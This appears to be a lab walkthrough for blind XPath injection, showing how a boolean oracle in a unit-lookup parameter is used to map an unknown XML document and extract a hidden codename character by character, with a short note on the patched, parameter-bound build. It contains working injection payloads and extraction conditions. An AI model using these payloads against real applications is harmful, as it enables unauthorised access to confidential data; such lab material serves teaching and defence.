# XP-01 · Organisation chart: mapping an unknown document blind

**Goal:** open the confidential Strategy Committee briefing at `/organization/briefings` with the initiative
codename hidden in the organisation document.
**Engine:** libxml2 2.14.6 through lxml 6.2.1, XPath 1.0.

## 1. The oracle

Sign in as `jordan.reyes` and open **Organisation**. `/organization?unit=OPS` shows the Operations unit;
`/organization?unit=XYZ` says the unit does not exist. The lookup is

```text
/organization//unit[@code='{unit}']
```

so `OPS' and (CONDITION) and 'a'='a` shows Operations exactly when CONDITION is true.

## 2. Map the document

You do not know the element names, so ask about the structure itself:

| Question | Condition |
|---|---|
| How many top-level branches? | `count(/*/*)=2` |
| How long is the second branch's name? | `string-length(name(/*/*[2]))=10` |
| What is its first letter? | `substring(name(/*/*[2]),1,1)='g'` |
| Does it contain a comment node? | `count(/*/*[2]/comment())=1` |
| Children, grand-children… | `count(/*/*[2]/*)`, `name(/*/*[2]/*[1])`, `name(/*/*[2]/*[1]/*[1])` |
| Attributes of a node | `count(X/@*)`, `name(X/@*[2])` |

Working down the second branch this way leads to a confidential initiative whose first child carries two
attributes; the second one is named `label`: `/*/*[2]/*[1]/*[1]/*[1]/@*[2]`. Use positional predicates
(`*[1]`), `name()`, `string-length()` and `substring()`; XPath 1.0 has no regular expressions and no
`lower-case()`.

## 3. Extract the codename

The label is 8 characters from `ABCDEFGHJKLMNPQRSTUVWXYZ23456789`. Binary-search each character with the index
trick:

```text
OPS' and (string-length(substring-before('ABCDEFGHJKLMNPQRSTUVWXYZ23456789', substring(/*/*[2]/*[1]/*[1]/*[1]/@*[2],1,1))) < 16) and 'a'='a
```

## 4. Open the briefing

Open **Organisation → Board briefings** (`/organization/briefings`) and enter the codename. The Strategy Committee
briefing opens and the lab is solved. The form allows 10 attempts per 5 minutes.

## 5. The patched build

The secure lookup binds `$code`: every condition is just part of a unit code that does not exist.
